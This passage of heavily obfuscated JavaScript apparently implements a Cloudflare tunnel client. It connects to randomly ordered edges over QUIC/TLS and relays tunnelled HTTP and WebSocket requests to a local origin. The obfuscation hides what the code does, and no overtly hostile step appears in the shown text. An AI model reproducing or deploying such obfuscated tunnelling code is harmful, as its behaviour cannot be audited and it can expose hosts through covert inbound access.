        while (a['UVAUH'](this[ly(0x63f)][ly(0x77b)], 0x4)) {
            const b = a[ly(0x852)](0x4, this[ly(0x63f)][ly(0x702)](0x1, 0x3));
            if (this[ly(0x63f)]['length'] < b)
                return;
            const c = Buffer[ly(0x877)](this[ly(0x63f)][ly(0x1b8)](0x0, b));
            this[ly(0x63f)] = this['handshakeBytes']['subarray'](b);
            let d;
            try {
                d = this['tls'][ly(0x761)](c);
            } catch (f) {
                this[ly(0xdfe)](a[ly(0x31e)](ly(0x989), f[ly(0x163)]));
                return;
            }
            if (this['tls'][ly(0xd6d)] && a['fgkKy'](this[ly(0xd6d)], null)) {
                const g = a['HgECI'][ly(0x136)]('|');
                let h = 0x0;
                while (!![]) {
                    switch (g[h++]) {
                    case '0':
                        this[ly(0xf43)] = Math['min'](a[ly(0xa54)](this[ly(0xe05)][ly(0xd6d)][a0c7['maxAckDelay']], undefined) ? 0x19 : this[ly(0xe05)][ly(0xd6d)][a0c7['maxAckDelay']], 0x64);
                        continue;
                    case '1':
                        this[ly(0xbf2)] = this['tls'][ly(0xd6d)][a0c7['initialMaxData']] || 0x0;
                        continue;
                    case '2':
                        this[ly(0x523)] = this['tls'][ly(0xd6d)][a0c7[ly(0x466)]] || 0x0;
                        continue;
                    case '3':
                        this[ly(0x340)][ly(0x16d)](a[ly(0x1120)](a['mvQcN'](a[ly(0x2f7)](a[ly(0x1019)](a['iBlhk'], this[ly(0xbf2)]) + a[ly(0xd02)], this[ly(0xd7)]), '\x20idle='), this[ly(0xe05)][ly(0xd6d)][a0c7[ly(0x5d9)]] || 0x0));
                        continue;
                    case '4':
                        this['peerStreamRemote'] = this[ly(0xe05)][ly(0xd6d)][a0c7[ly(0x11a5)]] || 0x0;
                        continue;
                    case '5':
                        this[ly(0xd6d)] = this[ly(0xe05)][ly(0xd6d)];
                        continue;
                    }
                    break;
                }
            }
            if (d !== null) {
                if (this[ly(0x3c1)]) {
                    const i = a['Sprvy'](a0cx, this['tls'][ly(0x88a)]);
                    if (i) {
                        this[ly(0xdfe)](a[ly(0x1019)]('edge\x20certificate\x20verification\x20failed:\x20', i));
                        return;
                    }
                }
                this[ly(0xbfb)][a0c4] = {
                    'send': d[ly(0x6a5)],
                    'recv': d[ly(0xff3)]
                }, this[ly(0x3e2)] = [{
                        'keys': d[ly(0xff3)],
                        'phase': 0x0
                    }], this[ly(0xf0a)][0x0] = d[ly(0x6a5)], this[ly(0x84a)][a0c3][ly(0xbf1)](d['finished'], ![]), this['handshakeComplete'] = !![];
                !d['verified'] && this['log'][ly(0x113d)](ly(0x29f));
                this[ly(0x340)][ly(0x16d)](a['Nsdwf'](a[ly(0x664)], this[ly(0xe05)][ly(0xfef)] || '?'));
                if (a[ly(0x5a7)](this[ly(0x106c)], null)) {
                    const j = this['settle'];
                    this[ly(0x106c)] = null, j[ly(0x7b6)](this);
                }
                this[ly(0x6b8)]();
                return;
            }
        }
    }
    [a0dc(0x23b)](a) {
        const lz = a0dc, b = {
                'ANqcz': lz(0x10db),
                'ZsJyq': function (f, g, h) {
                    return f(g, h);
                },
                'RnFUz': lz(0x23b)
            }, c = b[lz(0x4ab)]['split']('|');
        let d = 0x0;
        while (!![]) {
            switch (c[d++]) {
            case '0':
                b[lz(0x61c)](setTimeout, () => this[lz(0x1a3)](null), 0xc8);
                continue;
            case '1':
                this[lz(0x99e)]();
                continue;
            case '2':
                if (this[lz(0xba1)])
                    return;
                continue;
            case '3':
                this[lz(0x3e3)] = !![];
                continue;
            case '4':
                this[lz(0xfe1)] = a || b[lz(0xff8)];
                continue;
            }
            break;
        }
    }
    [a0dc(0xdfe)](a) {
        const lA = a0dc, b = {
                'cuWmU': function (c, d) {
                    return c + d;
                },
                'ZGppd': lA(0x19c)
            };
        if (this[lA(0xba1)])
            return;
        this['log'][lA(0x16d)](b['cuWmU'](b[lA(0x873)], a)), this[lA(0x1a3)](new Error(a));
    }
    [a0dc(0x1a3)](a) {
        const lB = a0dc, b = {
                'FLHvK': lB(0xba1),
                'bjRkr': function (c, d) {
                    return c !== d;
                },
                'ckswm': function (c, d) {
                    return c(d);
                },
                'pRkUQ': lB(0xb50)
            };
        if (this[lB(0xba1)])
            return;
        this[lB(0xba1)] = a ? a[lB(0x163)] : b[lB(0xb14)];
        b[lB(0x982)](this[lB(0x1044)], null) && (b['ckswm'](clearInterval, this[lB(0x1044)]), this[lB(0x1044)] = null);
        if (b[lB(0x982)](this[lB(0x10ee)], null)) {
            try {
                this[lB(0x10ee)][lB(0x23b)]();
            } catch (c) {
            }
            this[lB(0x10ee)] = null;
        }
        if (!this[lB(0x8b5)] && this['settle'] !== null) {
            const d = this[lB(0x106c)];
            this[lB(0x106c)] = null, d[lB(0x8a3)](a || new Error(b[lB(0x99)]));
        } else
            this['onClose'](a);
    }
}
function a0cA(a, b) {
    const lC = a0dc, c = {
            'AmEpb': function (f, g) {
                return f === g;
            }
        }, d = [];
    for (const [f, g] of a) {
        c[lC(0x710)](f[lC(0x9f4)](), b) && d[lC(0x685)](g);
    }
    return d;
}
function a0cB(a) {
    const lD = a0dc, b = {
            'izbUa': function (i, j) {
                return i >= j;
            },
            'Jnwms': function (i, j) {
                return i !== j;
            },
            'sjaZx': function (i, j) {
                return i + j;
            },
            'gqqNA': lD(0x115c),
            'YiCnZ': function (i, j) {
                return i + j;
            },
            'ZmaLT': function (i, j, k) {
                return i(j, k);
            },
            'liWPV': function (i, j, k) {
                return i(j, k);
            },
            'qnjTH': lD(0x51b),
            'FVHsY': lD(0x785),
            'fSfuZ': lD(0x9ae),
            'YjyUP': function (i, j) {
                return i > j;
            }
        }, c = new Map(), d = [];
    for (const [i, j] of a[lD(0xdf0)]) {
        if (b[lD(0xe5e)](i[lD(0xa15)](a0bS), 0x0)) {
            const k = i['split'](':');
            if (b[lD(0x898)](k['length'], 0x2))
                throw new Error(b[lD(0x10e9)](b['gqqNA'] + i, lD(0x8f9)));
            d[lD(0x685)]([
                k[0x1],
                j
            ]);
        } else
            c[lD(0xaca)](i, j);
    }
    let f = a['dest'];
    try {
        const l = new URL(a[lD(0x3a6)]);
        f = b[lD(0xade)](l[lD(0x50f)], l[lD(0xbc8)]);
    } catch (m) {
        f = a[lD(0x3a6)];
    }
    const g = Number(b['ZmaLT'](a0cA, d, lD(0xceb))[0x0]), h = b['liWPV'](a0cA, d, b[lD(0x6bf)])[lD(0x801)](',')[lD(0x9f4)]()['includes'](b['FVHsY']);
    return {
        'type': a[lD(0x143)],
        'method': c[lD(0x951)](a0bP) || b[lD(0x2fe)],
        'host': c[lD(0x951)](a0bQ) || '',
        'path': f[lD(0x1071)]('/') ? f : '/' + f,
        'headers': d,
        'contentLength': Number[lD(0xed)](g) && b[lD(0xae8)](g, 0x0) ? g : null,
        'bodyless': !h && !(Number['isInteger'](g) && b[lD(0xae8)](g, 0x0))
    };
}
function a0cC(a) {
    const lE = a0dc, b = {
            'aMZxN': function (d, f) {
                return d !== f;
            },
            'jDsMa': function (d, f) {
                return d >= f;
            }
        }, c = a['request'];
    if (c[lE(0xba3)])
        return !![];
    if (a[lE(0xe33)])
        return !![];
    return b[lE(0x895)](c['contentLength'], null) && b[lE(0x581)](a[lE(0xcf6)]['length'], c[lE(0x6e7)]);
}
class a0cD {
    constructor(a, b, c, d, f) {
        const lF = a0dc, g = { 'rHPNm': lF(0x72b) }, h = g['rHPNm'][lF(0x136)]('|');
        let i = 0x0;
        while (!![]) {
            switch (h[i++]) {
            case '0':
                this['sock'] = null;
                continue;
            case '1':
                this['log'] = f;
                continue;
            case '2':
                this[lF(0x10ed)] = [];
                continue;
            case '3':
                this[lF(0x68a)] = ![];
                continue;
            case '4':
                this['origin'] = d;
                continue;
            case '5':
                this['session'] = a;
                continue;
            case '6':
                this['request'] = c;
                continue;
            case '7':
                this[lF(0x25c)] = b;
                continue;
            case '8':
                this[lF(0xa93)] = [];
                continue;
            }
            break;
        }
    }
    [a0dc(0x3ca)](a) {
        const lG = a0dc, b = {
                'GgIbB': function (c, d) {
                    return c === d;
                }
            };
        if (b[lG(0x100a)](a, null))
            this[lG(0x10ed)][lG(0x685)](null);
        else
            a[lG(0x77b)] && this[lG(0x10ed)][lG(0x685)](a);
        this[lG(0x9ee)]();
    }
    [a0dc(0xc46)]() {
        const lH = a0dc;
        if (this[lH(0x68a)])
            return;
        this['stopped'] = !![], this[lH(0x9ee)]();
        if (this[lH(0x612)] !== null)
            try {
                this['sock']['destroy']();
            } catch (a) {
            }
    }
    [a0dc(0x9ee)]() {
        const lI = a0dc;
        for (const a of this[lI(0xa93)]) {
            a();
        }
        this[lI(0xa93)] = [];
    }
    async [a0dc(0x91d)]() {
        const lJ = a0dc;
        while (!this['stopped']) {
            if (this[lJ(0x10ed)][lJ(0x77b)])
                return this[lJ(0x10ed)][lJ(0x78d)]();
            await new Promise(a => this[lJ(0xa93)][lJ(0x685)](a));
        }
        return null;
    }
    async [a0dc(0x644)]() {
        const lK = a0dc, a = {
                'yqfLI': function (b, c) {
                    return b(c);
                },
                'NCesa': function (b, c) {
                    return b(c);
                },
                'vywdf': function (b, c) {
                    return b === c;
                },
                'VPqXA': lK(0x51b),
                'jZJPX': function (b, c) {
                    return b === c;
                },
                'czzdo': 'content-length',
                'TIJni': lK(0xe22),
                'pAbPR': lK(0x841),
                'jXqvG': function (b, c) {
                    return b + c;
                },
                'lNhfm': lK(0x10ef)
            };
        try {
            this[lK(0x612)] = await a[lK(0xea5)](a0bE, this[lK(0xaed)]), this['sendHandshake']();
            const b = await a[lK(0xea5)](a0bH, this[lK(0x612)]);
            if (b[lK(0xe84)] !== 0x65) {
                this[lK(0x690)][lK(0x112f)](this[lK(0x25c)][lK(0x536)], lK(0x1074) + b[lK(0xe84)], [[
                        a0bR,
                        a[lK(0xea5)](String, b[lK(0xe84)])
                    ]], !![]);
                try {
                    this[lK(0x612)][lK(0x1df)]();
                } catch (d) {
                }
                return;
            }
            const c = [[
                    a0bR,
                    a[lK(0x7ab)](String, b[lK(0xe84)])
                ]];
            for (const [f, g] of b['headers']) {
                const h = f['toLowerCase']();
                if (a['vywdf'](h, a[lK(0x835)]) || a[lK(0x3a1)](h, a[lK(0xccb)]))
                    continue;
                if (h[lK(0x1071)](lK(0xedf)) || h[lK(0x1071)](a['TIJni']) || h['startsWith'](a[lK(0xf84)]))
                    continue;
                c[lK(0x685)]([
                    a[lK(0x68b)](a0bS + ':', f),
                    g
                ]);
            }
            this['session'][lK(0x112f)](this[lK(0x25c)][lK(0x536)], '', c, ![]), this[lK(0xbd8)]()[lK(0x3e6)](() => {
            }), await this[lK(0x61b)](b[lK(0xd18)]);
        } catch (i) {
            this[lK(0x340)][lK(0x113d)](a[lK(0x68b)](a[lK(0x68b)](a[lK(0x68b)](lK(0xf60), this['state'][lK(0x536)]['id']), a[lK(0xb54)]), i)), this[lK(0x690)][lK(0x8f4)](this[lK(0x25c)], a[lK(0x7ab)](String, i[lK(0x163)] || i), 0x1f6);
        } finally {
            this[lK(0xc46)]();
        }
    }
    async [a0dc(0x61b)](a) {
        const lL = a0dc;
        a[lL(0x77b)] && this[lL(0x25c)]['stream'][lL(0x438)](a, ![]);
        for await (const b of this[lL(0x612)]) {
            if (this['stopped'])
                break;
            this[lL(0x25c)][lL(0x536)][lL(0x438)](b, ![]);
        }
        !this[lL(0x68a)] && this[lL(0x25c)][lL(0x536)]['write'](Buffer[lL(0xd72)](0x0), !![]);
    }
    async [a0dc(0xbd8)]() {
        const lM = a0dc, a = {
                'nVbFv': function (b, c) {
                    return b === c;
                }
            };
        while (!this[lM(0x68a)]) {
            const b = await this[lM(0x91d)]();
            if (a[lM(0x358)](b, null)) {
                try {
                    this[lM(0x612)]['end']();
                } catch (c) {
                }
                return;
            }
            try {
                this[lM(0x612)][lM(0x438)](b);
            } catch (d) {
                this['stopped'] = !![];
                return;
            }
        }
    }
    ['sendHandshake']() {
        const lN = a0dc, a = {
                'VIgoZ': function (i, j) {
                    return i + j;
                },
                'GBSdn': function (i, j) {
                    return i + j;
                },
                'XVrAb': lN(0x3c8),
                'FNFle': function (i, j) {
                    return i === j;
                },
                'dSwnd': lN(0x995),
                'yrZfp': function (i, j) {
                    return i === j;
                },
                'ECBWm': function (i, j) {
                    return i === j;
                },
                'QVYFh': lN(0x51b),
                'DhqOU': lN(0x950),
                'Juzad': function (i, j) {
                    return i === j;
                },
                'qIRMu': function (i, j) {
                    return i + j;
                },
                'MwVsN': lN(0x3c9),
                'ulNTy': 'Origin:\x20https://',
                'RZwlF': 'Sec-WebSocket-Key:\x20',
                'OMsrB': lN(0xc23),
                'WPlTm': lN(0x75c),
                'GaGif': lN(0xbc7),
                'tnlvn': function (i, j) {
                    return i + j;
                },
                'bGdFB': '\x0d\x0a\x0d\x0a',
                'LAGpb': lN(0xc8a)
            }, b = new URL(this[lN(0xaed)]), c = this[lN(0x5c7)][lN(0xd60)]['startsWith']('/') ? this[lN(0x5c7)][lN(0xd60)] : a[lN(0xe32)]('/', this['request']['path']), d = [a[lN(0xe32)](a[lN(0x8a5)](lN(0x114), c), a[lN(0x869)])];
        let f = ![], g = ![], h = ![];
        for (const [i, j] of this[lN(0x5c7)][lN(0x8d)]) {
            const k = i['toLowerCase']();
            if (a[lN(0x9a4)](k, a[lN(0x5f9)]) || a['yrZfp'](k, lN(0x349)) || k === lN(0x92d) || a[lN(0x778)](k, lN(0xceb)) || a[lN(0x5fd)](k, a[lN(0x4a7)]))
                continue;
            if (a[lN(0x5fd)](k, a[lN(0x929)]))
                f = !![];
            else {
                if (k === lN(0xa7d))
                    g = !![];
                else
                    a['Juzad'](k, lN(0xaed)) && (h = !![]);
            }
            d[lN(0x685)](a[lN(0xe32)](a['GBSdn'](i, ':\x20'), j));
        }
        d['push'](a[lN(0x2b3)](a[lN(0x13b)], b[lN(0x995)])), !h && this['request'][lN(0x995)] && d[lN(0x685)](a[lN(0xc6e)] + this[lN(0x5c7)][lN(0x995)]), !f && d[lN(0x685)](a[lN(0xe32)](a[lN(0xd12)], a0k[lN(0x28f)](0x10)['toString'](a[lN(0xd92)]))), !g && d[lN(0x685)](a[lN(0xd16)]), d[lN(0x685)](a[lN(0xb61)]), d[lN(0x685)](lN(0xfb9)), this['sock'][lN(0x438)](Buffer[lN(0x877)](a[lN(0x557)](d[lN(0x801)]('\x0d\x0a'), a[lN(0x377)]), a[lN(0xcf0)]));
    }
}
class a0cE {
    constructor(a, b, c, d, f, g, h) {
        const lO = a0dc;
        this[lO(0x6ec)] = a, this[lO(0xaed)] = b, this[lO(0x25d)] = c, this[lO(0xf70)] = d, this[lO(0xc85)] = f, this[lO(0x117d)] = g, this[lO(0x340)] = h, this[lO(0xb95)] = null, this[lO(0xa05)] = new Map(), this[lO(0xdac)] = new Set(), this[lO(0x68a)] = ![], this[lO(0x106c)] = null, this['done'] = new Promise((i, j) => {
            const lP = lO;
            this[lP(0x106c)] = {
                'resolve': i,
                'reject': j
            };
        }), this[lO(0x6ec)][lO(0x1e4)] = i => this[lO(0x1159)](i), this[lO(0x6ec)]['onStreamData'] = (i, j) => this[lO(0x56e)](i, j), this[lO(0x6ec)][lO(0xc16)] = i => this[lO(0x2e3)](i), this[lO(0x6ec)][lO(0xc13)] = i => this[lO(0xc46)](i);
    }
    ['run']() {
        const lQ = a0dc, a = this[lQ(0x6ec)]['openStream']();
        return this[lQ(0xb95)] = new a0bD(this[lQ(0x6ec)], a['id'], this[lQ(0x340)], { 'quic': !![] }), this[lQ(0xb95)]['start'](this[lQ(0x25d)], this['tunnelSecret'], this[lQ(0xc85)], this[lQ(0x117d)]), this[lQ(0x218)];
    }
    [a0dc(0xc46)](a) {
        const lR = a0dc;
        if (this[lR(0x68a)])
            return;
        this['stopped'] = !![], this['requests'][lR(0xc36)]();
        for (const b of this[lR(0xdac)]) {
            b[lR(0xc46)]();
        }
        this[lR(0xdac)]['clear'](), a ? this['settle'][lR(0x8a3)](a) : this[lR(0x106c)][lR(0x7b6)]();
    }
    [a0dc(0x1159)](a) {
        const lS = a0dc, b = {
                'lyLWW': function (c, d) {
                    return c !== d;
                },
                'JrvXv': function (c, d) {
                    return c & d;
                }
            };
        if (b[lS(0x998)](b[lS(0x9a0)](a['id'], 0x3), 0x1))
            return;
        this[lS(0xa05)][lS(0xaca)](a['id'], {
            'stream': a,
            'buffer': Buffer[lS(0xd72)](0x0),
            'body': Buffer[lS(0xd72)](0x0),
            'request': null,
            'websocket': ![],
            'relay': null,
            'ended': ![],
            'served': ![],
            'failed': ![]
        });
    }
    [a0dc(0x56e)](a, b) {
        const lT = a0dc, c = {
                'XXXNg': function (f, g) {
                    return f !== g;
                },
                'kzdvB': function (f, g) {
                    return f === g;
                }
            };
        if (c[lT(0x153)](this[lT(0xb95)], null) && c[lT(0x112c)](a['id'], this[lT(0xb95)][lT(0x50e)])) {
            this[lT(0xb95)][lT(0x3ca)](b);
            return;
        }
        const d = this[lT(0xa05)][lT(0x951)](a['id']);
        if (c[lT(0x112c)](d, undefined) || d['failed'])
            return;
        if (d['request'] === null)
            d['buffer'] = Buffer[lT(0x10da)]([
                d[lT(0xce1)],
                b
            ]), this[lT(0xfc4)](d);
        else
            b[lT(0x77b)] && (d[lT(0x9ec)] && d[lT(0xec2)] !== null ? d[lT(0xec2)][lT(0x3ca)](b) : d[lT(0xcf6)] = Buffer['concat']([
                d['body'],
                b
            ]));
        this[lT(0xe8)](d);
    }
    [a0dc(0x2e3)](a) {
        const lU = a0dc, b = {
                'CmKop': function (d, f) {
                    return d !== f;
                },
                'vAOrG': function (d, f) {
                    return d === f;
                },
                'YFRju': function (d, f) {
                    return d !== f;
                }
            };
        if (b[lU(0xe3a)](this[lU(0xb95)], null) && a['id'] === this[lU(0xb95)][lU(0x50e)]) {
            this[lU(0xb95)][lU(0x10c)] = !![];
            return;
        }
        const c = this[lU(0xa05)][lU(0x951)](a['id']);
        if (b['vAOrG'](c, undefined))
            return;
        c[lU(0xe33)] = !![];
        if (c[lU(0x9ec)] && b['CmKop'](c[lU(0xec2)], null)) {
            c['relay']['feed'](null);
            return;
        }
        b['YFRju'](c[lU(0x5c7)], null) ? this[lU(0xe8)](c) : this[lU(0xa05)][lU(0x7b1)](a['id']);
    }
    [a0dc(0xfc4)](a) {
        const lV = a0dc, b = {
                'oNDjl': function (h, i) {
                    return h < i;
                },
                'xUvDz': function (h, i) {
                    return h + i;
                },
                'pBvkI': 'stream\x20',
                'zQmUn': lV(0xc1f),
                'ZYRjF': function (h, i) {
                    return h !== i;
                },
                'RtUlb': lV(0xc8a),
                'YqyoC': function (h, i) {
                    return h + i;
                },
                'Etvya': lV(0x51e),
                'LEXBP': function (h, i, j) {
                    return h(i, j);
                },
                'ZFgIg': function (h, i) {
                    return h(i);
                },
                'fSVij': lV(0x8e4),
                'rrNgZ': function (h, i) {
                    return h === i;
                },
                'TnUGv': function (h, i) {
                    return h + i;
                }
            }, c = a['buffer'];
        if (b['oNDjl'](c['length'], a0bM[lV(0x77b)]))
            return;
        if (!c['subarray'](0x0, a0bK[lV(0x77b)])[lV(0x587)](a0bK)) {
            this[lV(0x340)][lV(0x113d)](b[lV(0xa66)](b[lV(0xa66)](b[lV(0xa3c)], a[lV(0x536)]['id']), b['zQmUn'])), a[lV(0xc60)] = !![];
            return;
        }
        if (b[lV(0x27d)](c[lV(0x1b8)](0x6, 0x8)[lV(0x1165)](b[lV(0x37c)]), '01')) {
            this['log'][lV(0x113d)](b[lV(0xa66)](b[lV(0xa66)](b[lV(0xdf5)](b[lV(0xa3c)], a[lV(0x536)]['id']), b[lV(0x676)]), c['subarray'](0x6, 0x8)['toString'](lV(0xc8a)))), a[lV(0xc60)] = !![];
            return;
        }
        const [d, f] = b['LEXBP'](a0bm, c[lV(0x1b8)](a0bM[lV(0x77b)]), 0x1);
        if (!d[lV(0x77b)])
            return;
        let g;
        try {
            g = b[lV(0x106a)](a0bs, d[0x0]);
        } catch (h) {
            this[lV(0x340)][lV(0x113d)](b[lV(0xdf5)](b[lV(0xa66)](b[lV(0xa66)](b[lV(0xa3c)], a['stream']['id']), b[lV(0x9ab)]), h)), a[lV(0xc60)] = !![];
            return;
        }
        a['body'] = f, a['buffer'] = Buffer[lV(0xd72)](0x0);
        try {
            a['request'] = a0cB(g), b[lV(0x46b)](a[lV(0x5c7)]['type'], a0bO[lV(0x9ec)]) && (a['websocket'] = !![]);
        } catch (i) {
            this['log'][lV(0x113d)](b[lV(0x7cc)](b[lV(0x7cc)](b['YqyoC'](b[lV(0xa3c)], a[lV(0x536)]['id']), ':\x20'), i)), a['failed'] = !![], this[lV(0x8f4)](a, b[lV(0x106a)](String, i[lV(0x163)] || i), 0x1f6);
        }
    }
    [a0dc(0xe8)](a) {
        const lW = a0dc, b = {
                'IzlBh': function (c, d) {
                    return c === d;
                },
                'RpABG': function (c, d) {
                    return c(d);
                }
            };
        if (a[lW(0x6cd)] || b['IzlBh'](a[lW(0x5c7)], null) || a['failed'] || !b['RpABG'](a0cC, a))
            return;
        a['served'] = !![], this[lW(0x2d1)](a);
    }
    async [a0dc(0x2d1)](a) {
        const lX = a0dc, b = {
                'abmrO': function (f, g) {
                    return f + g;
                },
                'QXrEe': lX(0x54a),
                'Zkznf': function (f, g, h, i, j, k) {
                    return f(g, h, i, j, k);
                },
                'GXttJ': function (f, g) {
                    return f(g);
                },
                'gOjUj': function (f, g) {
                    return f === g;
                },
                'ByfPq': 'transfer-encoding',
                'UglqX': function (f, g) {
                    return f + g;
                },
                'MBMUY': function (f, g) {
                    return f + g;
                },
                'borjU': ':Content-Type',
                'MyJSk': lX(0x24b),
                'fFeov': function (f, g) {
                    return f(g);
                }
            }, c = a['stream'], d = a[lX(0x5c7)];
        try {
            if (d[lX(0x143)] === a0bO[lX(0x9ec)]) {
                this['serveWebsocket'](a);
                return;
            }
            if (d[lX(0x143)] !== a0bO['http'])
                throw new Error(b[lX(0xcac)](lX(0x379), d[lX(0x143)]) + b['QXrEe']);
            const f = await b[lX(0xe7f)](a0bG, this[lX(0xaed)], d[lX(0xbf0)], d[lX(0xd60)], d['headers'], a[lX(0xcf6)]), g = [[
                        a0bR,
                        b[lX(0x5aa)](String, b['gOjUj'](f['status'], 0x65) ? 0xc8 : f[lX(0xe84)])
                    ]];
            let h = ![];
            for (const [i, j] of f['headers']) {
                const k = i[lX(0x9f4)]();
                if (b[lX(0xc05)](k, b[lX(0x899)]))
                    continue;
                b['gOjUj'](k, lX(0x769)) && (h = !![]), g['push']([
                    b['UglqX'](b[lX(0x11d)](a0bS, ':'), i),
                    j
                ]);
            }
            if (!h) {
                const l = b[lX(0x5aa)](a0bv, d[lX(0xd60)]);
                l && g[lX(0x685)]([
                    a0bS + b[lX(0x90f)],
                    l
                ]);
            }
            this[lX(0x112f)](c, '', g, ![]);
            for await (const m of f[lX(0xcf6)]) {
                c[lX(0x438)](m, ![]);
            }
            c[lX(0x438)](Buffer[lX(0xd72)](0x0), !![]);
        } catch (n) {
            this[lX(0x340)][lX(0x113d)](b[lX(0x27f)](lX(0xc80) + c['id'] + b[lX(0xd36)], n)), this['respond'](a, b[lX(0x3f6)](String, n[lX(0x163)] || n), 0x1f6);
        } finally {
            !a[lX(0x9ec)] && this[lX(0xa05)]['delete'](c['id']);
        }
    }
    [a0dc(0xd4b)](a) {
        const lY = a0dc, b = new a0cD(this, a, a[lY(0x5c7)], this[lY(0xaed)], this[lY(0x340)]);
        a['relay'] = b, this[lY(0xdac)]['add'](b), a[lY(0xcf6)][lY(0x77b)] && (b[lY(0x3ca)](a[lY(0xcf6)]), a[lY(0xcf6)] = Buffer[lY(0xd72)](0x0)), b[lY(0x644)]()[lY(0x3e6)](() => {
        })[lY(0x7e)](() => {
            const lZ = lY;
            this[lZ(0xdac)][lZ(0x7b1)](b), this[lZ(0xa05)][lZ(0x7b1)](a['stream']['id']);
        });
    }
    ['respond'](a, b, c) {
        const m0 = a0dc, d = {
                'dEwDL': function (f, g) {
                    return f(g);
                }
            };
        this[m0(0x112f)](a[m0(0x536)], b, [[
                a0bR,
                d[m0(0x135)](String, c)
            ]], !![]);
    }
    [a0dc(0x112f)](a, b, c, d) {
        const m1 = a0dc, f = {
                'xqycV': function (g, h, i) {
                    return g(h, i);
                }
            };
        if (this[m1(0x68a)] || a[m1(0x6a5)][m1(0x257)])
            return;
        a[m1(0x438)](Buffer[m1(0x10da)]([
            a0bM,
            f[m1(0x673)](a0bt, b, c)
        ]), d);
    }
}
async function a0cF(a, b, c) {
    const m2 = a0dc, d = {
            'IlcoN': function (h, i) {
                return h === i;
            },
            'SWLQy': function (h, i) {
                return h + i;
            },
            'BltxX': m2(0x10ef),
            'ngVPT': m2(0x5c5),
            'EgRpq': function (h, i) {
                return h + i;
            }
        }, f = a0b2[m2(0xb3a)]()[m2(0xc7d)](() => Math[m2(0xafe)]() - 0.5);
    let g = null;
    for (const h of f) {
        const i = new a0cz({
            'logger': a,
            'host': h,
            'port': a0b3,
            'serverName': a0bV,
            'alpn': a0bU,
            'idleTimeout': b === undefined ? 0x7530 : b,
            'verifyCertificate': d[m2(0x1a5)](c, !![])
        });
        try {
            return await i[m2(0x342)](), a[m2(0xc59)](d[m2(0x11ab)](m2(0x467) + h + ':' + a0b3, m2(0xf86))), i;
        } catch (j) {
            g = j, a[m2(0x113d)](d[m2(0x11ab)]('edge\x20', h) + d[m2(0xaac)] + j[m2(0x163)]);
            try {
                i['close'](d['ngVPT']);
            } catch (k) {
            }
        }
    }
    throw new Error(d[m2(0x360)]('all\x20Cloudflare\x20edges\x20failed:\x20', g));
}
const a0cG = 0x2;
function a0cH(a, b, c) {
    const d = {
            'YkBMn': function (g, h, i) {
                return g(h, i);
            },
            'PzFNw': function (g, h) {
                return g < h;
            }
        }, f = d['YkBMn'](parseInt, process.env[a] || '', 0xa);
    if (!Number['isInteger'](f) || d['PzFNw'](f, c))
        return b;
    return f;
}
const a0cI = a0cH(a0dc(0xdf8), 0x5, 0x2), a0cJ = 0x1e, a0cK = a0cH(a0dc(0x103d), 0x2, 0x1), a0cL = a0cH(a0dc(0x116c), 0x12c, 0x3c);
function a0cM(a) {
    const m3 = a0dc, b = {
            'PBHJX': function (d, f) {
                return d <= f;
            },
            'TWoUf': function (d, f) {
                return d - f;
            },
            'tKrSH': function (d, f) {
                return d * f;
            }
        };
    if (b[m3(0xd9a)](a, 0x0))
        return a0cK;
    const c = Math[m3(0x640)](b[m3(0x36d)](a, 0x1), 0xa);
    return Math[m3(0x640)](b['tKrSH'](a0cK, 0x2 ** c), a0cL);
}
function a0cN(a, b = 0x12c) {
    const m4 = a0dc, c = {
            'LCAVr': function (d, f) {
                return d == f;
            }
        };
    if (c[m4(0xca5)](a, null))
        return null;
    return String(a)[m4(0xb3a)](0x0, b);
}
function a0cO() {
    const m5 = a0dc;
    return new Date()[m5(0x82f)]()[m5(0xe3b)](/\.\d{3}Z$/, 'Z');
}
const a0cP = ((() => {
    const m6 = a0dc, a = {
            'qmtfX': function (c, d, f) {
                return c(d, f);
            },
            'MjFHl': function (c, d) {
                return c < d;
            },
            'DenTW': function (c, d) {
                return c * d;
            }
        }, b = a['qmtfX'](parseInt, process.env.KISAMA_ARGO_IDLE_TIMEOUT || '', 0xa);
    if (!Number[m6(0xed)](b) || a[m6(0x858)](b, 0x0))
        return a[m6(0x26a)](0x12c, 0x3e8);
    return b === 0x0 ? 0x0 : a[m6(0x26a)](Math['max'](b, 0xa), 0x3e8);
})());
function a0cQ(a) {
    const m7 = a0dc, b = {
            'riHNs': 'utf8',
            'Pvvui': function (c, d) {
                return c === d;
            },
            'tyDZz': m7(0x810),
            'fUpRi': function (c, d) {
                return c === d;
            },
            'ypuyh': m7(0x443)
        };
    if (Buffer[m7(0x4ae)](a))
        try {
            const c = JSON[m7(0x29e)](a['toString'](b[m7(0x675)]));
            return c && b[m7(0xa32)](typeof c, m7(0x443)) ? c : {};
        } catch (d) {
            return {};
        }
    if (b[m7(0xa32)](typeof a, b[m7(0x781)])) {
        const f = a[m7(0xa4d)]();
        if (f)
            try {
                return JSON[m7(0x29e)](f);
            } catch (g) {
            }
        return {};
    }
    return a && b[m7(0xbb4)](typeof a, b[m7(0xf94)]) ? a : {};
}
class a0cR {
    constructor(a) {
        const m8 = a0dc;
        this[m8(0x340)] = a, this[m8(0xc62)] = new Map(), this[m8(0x100e)] = null, this['_connectEdge'] = a0bJ, this[m8(0x615)] = a0bB;
    }
    async [a0dc(0x9d1)](a, b, c = ![], d = null) {
        const m9 = a0dc, f = {
                'jrySA': function (u, v) {
                    return u + v;
                },
                'gsZdf': function (u, v) {
                    return u + v;
                },
                'hVMDj': m9(0x1178),
                'OBEXp': m9(0x4b6),
                'TngMl': m9(0xc60),
                'uVWvF': function (u, v) {
                    return u(v);
                },
                'xPaxN': 'api',
                'YWWsf': function (u, v) {
                    return u !== v;
                },
                'VQpbv': function (u, v) {
                    return u !== v;
                },
                'tHtzu': function (u, v) {
                    return u !== v;
                },
                'LhrKr': function (u, v, w, x) {
                    return u(v, w, x);
                },
                'wimQx': function (u, v) {
                    return u > v;
                },
                'TaYgy': m9(0x217),
                'MpviG': m9(0xa3e),
                'MGSoW': function (u, v) {
                    return u + v;
                },
                'QAlPt': m9(0x102e),
                'bgnOx': function (u, v) {
                    return u === v;
                },
                'qdDJq': 'https://',
                'NrYAi': function (u, v) {
                    return u + v;
                },
                'ufXrO': 'quic',
                'ieTUl': m9(0x97d),
                'csXXS': function (u, v) {
                    return u(v);
                },
                'NJnQp': function (u) {
                    return u();
                },
                'qwuYD': function (u, v) {
                    return u !== v;
                },
                'jjbtB': function (u, v) {
                    return u(v);
                },
                'wfrmk': function (u, v) {
                    return u + v;
                },
                'kfARd': function (u, v) {
                    return u + v;
                },
